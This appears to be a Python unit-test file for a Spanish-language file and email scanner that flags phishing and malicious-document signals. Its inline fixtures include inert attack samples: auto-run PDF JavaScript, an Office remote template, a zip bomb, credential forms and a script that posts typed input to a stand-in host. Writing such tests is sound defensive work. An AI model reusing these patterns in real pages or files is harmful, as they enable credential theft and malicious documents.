import io
import unittest
import zipfile
from pathlib import Path

from pypdf import PdfWriter
from pypdf.generic import DictionaryObject, NameObject, TextStringObject

import faro.engine as engine
from faro.engine import MAX_BYTES, analyze
from faro.service import isolated_analysis

SAMPLES = Path(__file__).parents[1] / "faro" / "samples"

def pdf_with_action(action=None, encrypted=False):
    writer = PdfWriter()
    writer.add_blank_page(width=612, height=792)
    if action:
        writer._root_object[NameObject("/OpenAction")] = DictionaryObject({NameObject("/S"):NameObject(action), NameObject("/JS"):TextStringObject("/* muestra inofensiva */")})
    if encrypted:
        writer.encrypt("solo-pruebas")
    stream = io.BytesIO()
    writer.write(stream)
    return stream.getvalue()

def office(parts):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as z:
        z.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="urn:test"><w:p>Documento normal</w:p></w:document>')
        for name, content in parts.items():
            z.writestr(name, content)
    return stream.getvalue()

class EngineTests(unittest.TestCase):
    def test_legitimate_pdf(self):
        r = analyze((SAMPLES / "legitimo.pdf").read_bytes(), "legitimo.pdf")
        self.assertEqual((r["status"],r["risk"],r["score"]), ("complete","low",0))

    def test_html_demo_explains_credential_risk(self):
        r = analyze((SAMPLES / "verificacion.html").read_bytes(), "verificacion.html")
        self.assertEqual(r["risk"],"high")
        self.assertEqual(r["score"],60)
        self.assertTrue(all(s["explanation"] and s["evidence"] for s in r["signals"]))
        self.assertTrue(all(link["host"].endswith(".invalid") for link in r["links"]))

    def test_disguised_content(self):
        r=analyze((SAMPLES / "contenido_disfrazado.pdf").read_bytes(),"contenido_disfrazado.pdf")
        self.assertEqual(r["file"]["type"],"html")
        self.assertIn("file.extension_mismatch",[s["id"] for s in r["signals"]])

    def test_repeated_signals_do_not_inflate_score(self):
        r=analyze(b"Urgente "*200+b"http://127.0.0.1/a "*100,"nota.txt")
        self.assertEqual(r["score"],25)
        self.assertEqual(len(r["links"]),1)

    def test_real_host_after_userinfo(self):
        r=analyze(b"https://banco.example@receptor.example.invalid/login","nota.txt")
        self.assertEqual(r["links"][0]["host"],"receptor.example.invalid")
        self.assertIn("url.userinfo",[s["id"] for s in r["signals"]])

    def test_unknown_binary_never_low_risk(self):
        r=analyze(b"MZ\x00\x00\xff\x00","reporte.pdf.exe")
        self.assertEqual(r["status"],"unsupported")
        self.assertNotEqual(r["risk"],"low")

    def test_double_extension_applies_to_binaries(self):
        r=analyze(b"MZ\x90\x00\xff\x00","factura.pdf.exe")
        self.assertEqual(r["status"],"unsupported")
        self.assertIn("file.double_extension",[s["id"] for s in r["signals"]])
        self.assertEqual(r["risk"],"medium")

    def test_common_text_formats_are_not_mismatches(self):
        for name in ("alumnos.csv","notas.md","datos.json","bitacora.log","LEEME"):
            r=analyze(b"nombre,edad\nAna,20\n",name)
            self.assertEqual((r["file"]["type"],r["score"],r["risk"]),("text",0,"low"),name)

    def test_text_disguised_as_document_is_flagged(self):
        r=analyze(b"Esto es solo texto plano.","factura.pdf")
        self.assertEqual(r["file"]["type"],"text")
        self.assertIn("file.extension_mismatch",[s["id"] for s in r["signals"]])

    def test_bom_only_file_is_empty_text(self):
        r=analyze(b"\xef\xbb\xbf","vacio.txt")
        self.assertEqual((r["file"]["type"],r["status"],r["score"]),("text","complete",0))

    def test_long_pdf_is_complete(self):
        writer = PdfWriter()
        for _ in range(164):
            writer.add_blank_page(width=612, height=792)
        stream = io.BytesIO()
        writer.write(stream)
        r = analyze(stream.getvalue(), "norma.pdf")
        self.assertEqual((r["status"], r["risk"], r["score"]), ("complete", "low", 0))
        self.assertEqual(r["details"]["pages"], 164)
        self.assertEqual(r["warnings"], [])

    def test_pdf_text_time_budget_marks_partial(self):
        writer = PdfWriter()
        for _ in range(6):
            writer.add_blank_page(width=612, height=792)
        stream = io.BytesIO()
        writer.write(stream)
        original = engine.PDF_TEXT_SECONDS
        engine.PDF_TEXT_SECONDS = -1
        try:
            r = analyze(stream.getvalue(), "largo.pdf")
        finally:
            engine.PDF_TEXT_SECONDS = original
        self.assertEqual((r["status"], r["risk"]), ("partial", "unknown"))
        self.assertTrue(any("de 6 páginas" in w for w in r["warnings"]))

    def test_invalid_pdf_is_incomplete(self):
        r=analyze(b"%PDF-1.7\nNo es un PDF real","roto.pdf")
        self.assertEqual((r["status"],r["risk"]),("partial","unknown"))

    def test_encrypted_pdf_is_not_safe(self):
        r=analyze(pdf_with_action(encrypted=True),"cifrado.pdf")
        self.assertEqual((r["status"],r["risk"]),("partial","unknown"))

    def test_pdf_objects(self):
        r=analyze(pdf_with_action("/JavaScript"),"acciones.pdf")
        self.assertIn("pdf.javascript",[s["id"] for s in r["signals"]])
        self.assertIn("pdf.auto_action",[s["id"] for s in r["signals"]])

    def test_office_relationships(self):
        r=analyze(office({"word/_rels/document.xml.rels":'<Relationships xmlns="urn:test"><Relationship Type="attachedTemplate" TargetMode="External" Target="https://destino.example.invalid/template.dotm"/></Relationships>'}),"clase.docx")
        self.assertEqual(r["file"]["type"],"docx")
        self.assertIn("office.remote_template",[s["id"] for s in r["signals"]])

    def test_macros_are_presence_only_and_partial(self):
        r=analyze(office({"word/vbaProject.bin":b"inofensivo"}),"clase.docm")
        self.assertEqual(r["status"],"partial")
        self.assertIn("office.macros",[s["id"] for s in r["signals"]])

    def test_xml_entities_rejected(self):
        r=analyze(office({"word/extra.xml":'<!DOCTYPE x [<!ENTITY a "b">]><x>&a;</x>'}),"clase.docx")
        self.assertEqual(r["status"],"partial")
        self.assertTrue(any("DTD" in w for w in r["warnings"]))

    def test_zip_expansion_rejected(self):
        stream=io.BytesIO()
        with zipfile.ZipFile(stream,"w",compression=zipfile.ZIP_DEFLATED) as z:
            z.writestr("word/data.xml","A"*300000)
        r=analyze(stream.getvalue(),"bomba.docx")
        self.assertEqual((r["status"],r["risk"]),("partial","unknown"))

    def test_link_limit_marks_partial(self):
        r=analyze(" ".join(f"https://destino{i}.example.invalid" for i in range(205)).encode(),"links.txt")
        self.assertEqual(len(r["links"]),200)
        self.assertEqual(r["status"],"partial")

    def test_empty_and_large_rejected(self):
        for data in (b"",b"x"*(MAX_BYTES+1)):
            with self.assertRaises(ValueError):
                analyze(data,"archivo.txt")

    def test_isolated_process(self):
        r=isolated_analysis(b"Hola, mundo.","hola.txt")
        self.assertEqual(r["status"],"complete")
        self.assertEqual(len(r["file"]["sha256"]),64)

    def test_html_fragment_with_html_extension_is_not_a_mismatch(self):
        # Hallazgo de la evaluación con archivos reales: plantillas y fragmentos HTML sin <html>.
        fragment = b'<!--{"Title": "Especificacion"}-->\n<h2 id="a">Introduccion</h2>\n<p>Texto del documento.</p>\n'
        r = analyze(fragment, "especificacion.html")
        self.assertEqual(r["file"]["type"], "html")
        self.assertNotIn("file.extension_mismatch", [s["id"] for s in r["signals"]])

    def test_plain_text_named_html_is_still_text_without_tags(self):
        r = analyze(b"Solo texto, sin etiquetas.", "nota.html")
        self.assertEqual(r["file"]["type"], "text")
        self.assertNotIn("file.extension_mismatch", [s["id"] for s in r["signals"]])

    def test_html_content_named_pdf_is_still_a_mismatch(self):
        r = analyze(b"<html><body><form><input type='password'></form></body></html>", "factura.pdf")
        self.assertIn("file.extension_mismatch", [s["id"] for s in r["signals"]])


def mail(headers, body="Hola, te comparto la agenda de la reunión.", attachments=()):
    from email.message import EmailMessage
    msg = EmailMessage()
    for key, value in headers.items():
        msg[key] = value
    msg.set_content(body)
    for name, data, mime in attachments:
        maintype, subtype = mime.split("/")
        msg.add_attachment(data, maintype=maintype, subtype=subtype, filename=name)
    return msg.as_bytes()


BASE_HEADERS = {"From": "Ana Pérez <ana@empresa.example.com>", "To": "equipo@empresa.example.com",
                "Subject": "Agenda", "Date": "Mon, 7 Dec 2026 09:00:00 -0600", "Message-ID": "<1@empresa.example.com>"}


class EmailTests(unittest.TestCase):
    def ids(self, report):
        return {s["id"] for s in report["signals"]}

    def test_demo_email_explains_spoofing(self):
        r = analyze((SAMPLES / "correo_sospechoso.eml").read_bytes(), "correo_sospechoso.eml")
        self.assertEqual((r["file"]["type"], r["status"], r["risk"]), ("eml", "complete", "high"))
        self.assertTrue({"email.display_name_spoof", "email.reply_to_mismatch", "email.auth_fail", "html.link_mismatch"} <= self.ids(r))
        self.assertEqual(r["details"]["attachments"][0]["name"], "estado_de_cuenta.pdf")
        self.assertEqual(r["details"]["attachments"][0]["score"], 0)

    def test_ordinary_email_has_no_signals(self):
        headers = dict(BASE_HEADERS, **{"Authentication-Results": "mx.empresa.example.com; spf=pass; dkim=pass; dmarc=pass"})
        r = analyze(mail(headers), "agenda.eml")
        self.assertEqual((r["file"]["type"], r["score"], r["status"]), ("eml", 0, "complete"))

    def test_same_organization_reply_to_is_not_flagged(self):
        r = analyze(mail(dict(BASE_HEADERS, **{"Reply-To": "soporte@ayuda.empresa.example.com"})), "a.eml")
        self.assertNotIn("email.reply_to_mismatch", self.ids(r))

    def test_attachments_are_analyzed_with_the_same_engine(self):
        form = b"<html><body><form action='https://x.example.invalid/r'><input type='password'></form></body></html>"
        r = analyze(mail(BASE_HEADERS, attachments=[("acceso.html", form, "text/html"), ("factura.pdf.js", b"// inofensivo", "application/javascript")]), "a.eml")
        self.assertTrue({"html.password", "html.credential_destination", "email.dangerous_attachment", "file.double_extension"} <= self.ids(r))
        evidence = next(s for s in r["signals"] if s["id"] == "html.password")["evidence"][0]
        self.assertTrue(evidence.startswith("Adjunto acceso.html:"))

    def test_nested_email_is_listed_but_not_recursed(self):
        inner = mail(BASE_HEADERS, attachments=[("acceso.html", b"<html><form><input type='password'></form></html>", "text/html")])
        r = analyze(mail(BASE_HEADERS, attachments=[("reenviado.eml", inner, "application/octet-stream")]), "a.eml")
        self.assertEqual(r["details"]["attachments"][0]["kind"], "eml")
        self.assertNotIn("html.password", self.ids(r))
        self.assertTrue(any("no se analizó" in w for w in r["warnings"]))

    def test_text_that_starts_like_a_header_is_still_text(self):
        r = analyze(b"From: notas personales\nlista de compras", "notas.txt")
        self.assertEqual(r["file"]["type"], "text")

    def test_script_that_sends_typed_data_is_flagged(self):
        page = b"<html><body><input id='p'><script>fetch('https://r.example.invalid/x',{method:'POST',body:p.value})</script></body></html>"
        self.assertIn("html.script_exfil", self.ids(analyze(page, "p.html")))

    def test_script_without_typed_data_is_not_flagged(self):
        page = b"<html><body><script>fetch('https://cdn.example.invalid/datos.json').then(r=>r.json())</script></body></html>"
        self.assertNotIn("html.script_exfil", self.ids(analyze(page, "p.html")))

if __name__=="__main__":
    unittest.main()
